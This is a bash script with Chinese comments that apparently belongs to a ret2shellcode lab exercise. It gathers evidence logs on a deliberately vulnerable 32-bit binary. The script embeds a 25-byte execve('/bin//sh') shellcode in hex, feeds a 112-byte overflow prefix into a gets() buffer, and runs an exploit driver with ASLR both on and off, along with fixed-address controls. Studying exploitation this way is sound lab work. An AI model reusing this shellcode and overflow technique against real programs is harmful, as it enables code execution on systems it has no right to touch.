#!/usr/bin/env bash
# 重新生成 ret2shellcode 新方案（栈上 shellcode + 运行时定位）的证据日志。
# 用法：在 experiments/02-ret2shellcode 下执行 ./src/live-evidence.sh
set -u
cd "$(dirname "$0")/.." || exit 1
TS=$(date -Is)
mkdir -p logs
PY="$(cd ../.. && pwd)/.venv/bin/python"

{
    echo "# ret2shellcode 静态证据（live 方案）"
    echo "$TS"
    echo
    echo "## file"
    file original/ret2shellcode
    echo
    echo "## sha256（原始文件与运行副本）"
    sha256sum original/ret2shellcode work/ret2shellcode
    echo
    echo "## checksec"
    checksec --file=original/ret2shellcode --format=json
    echo
    echo "## readelf -h"
    readelf -h original/ret2shellcode
    echo
    echo "## readelf -lW"
    readelf -lW original/ret2shellcode
    echo
    echo "## readelf -d"
    readelf -d original/ret2shellcode
    echo
    echo '## "/bin/sh" 字符串计数'
    strings -a original/ret2shellcode | grep -c '/bin/sh' || true
    echo
    echo "## main 反汇编"
    objdump -d -M intel original/ret2shellcode | sed -n '/<main>:/,/^$/p'
} > "logs/2026-12-10-15-live-static.log" 2>&1

# 16：gets 阻塞时的进程映射（栈 rwxp、buf2 rw-p）
"$PY" - > "logs/2026-12-10-16-live-maps.log" 2>&1 <<'PY'
import subprocess, time
from pathlib import Path
SC = bytes.fromhex("31c050682f2f7368682f62696e89e3505389e131d2b00bcd80")
prefix = SC + b"EX2AMARK" + b"A" * (112 - len(SC) - 8)
p = subprocess.Popen(["./work/ret2shellcode"], stdin=subprocess.PIPE,
                     stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
p.stdin.write(prefix); p.stdin.flush()
time.sleep(0.3)
print("# gets 阻塞时的 /proc/%d/maps（前缀 112 字节已写入 buf）" % p.pid)
for line in open(f"/proc/{p.pid}/maps"):
    if "ret2shellcode" in line or "[stack]" in line or "[heap]" in line:
        print(line.rstrip())
p.kill()
PY

# 17：单次运行时定位利用
{
    echo "# ret2shellcode 运行时定位利用（ASLR 开启）"
    echo "$TS"
    echo
    "$PY" src/exploit_ret2shellcode_live.py
    echo "driver rc=$?"
} > "logs/2026-12-10-17-live-locate.log" 2>&1

# 18：3 次重复（地址应各不相同）
{
    echo "# ret2shellcode 运行时定位：3 次重复"
    echo "$TS"
    bash src/run_trials.sh
} > "logs/2026-12-10-18-live-trials.log" 2>&1

# 19：对照实验 + 基线
{
    echo "# ret2shellcode 对照实验"
    echo "$TS"
    echo
    echo "## 对照 1：返回到 buf2（0x0804a080），栈方案前缀 + 固定返回地址"
    "$PY" src/exploit_ret2shellcode_live.py --ret-addr 0x804a080
    echo "driver rc=$?"
    echo
    echo "## 对照 2：固定栈地址 0xffffdcbc，保留 ASLR"
    "$PY" src/exploit_ret2shellcode_live.py --ret-addr 0xffffdcbc
    echo "driver rc=$?"
    echo
    echo "## 基线：正常输入 hello"
    printf 'hello\n' | ./work/ret2shellcode
    echo "target rc=$?"
} > "logs/2026-12-10-19-live-controls.log" 2>&1

# 21：shellcode 字节与反汇编
{
    echo "# 25 字节 shellcode 检查"
    echo "$TS"
    echo
    echo "## hex"
    xxd -p work/shellcode.bin
    echo
    echo "## size / NUL / LF"
    "$PY" - <<'PY'
data = open("work/shellcode.bin", "rb").read()
print("len =", len(data))
print("NUL =", data.count(0))
print("LF  =", data.count(10))
PY
    echo
    echo "## 反汇编"
    objdump -D -b binary -m i386 -M intel work/shellcode.bin
} > "logs/2026-12-10-21-live-shellcode.log" 2>&1

echo "logs written:"
ls -1 logs/2026-12-10-{15,16,17,18,19,21}-*.log
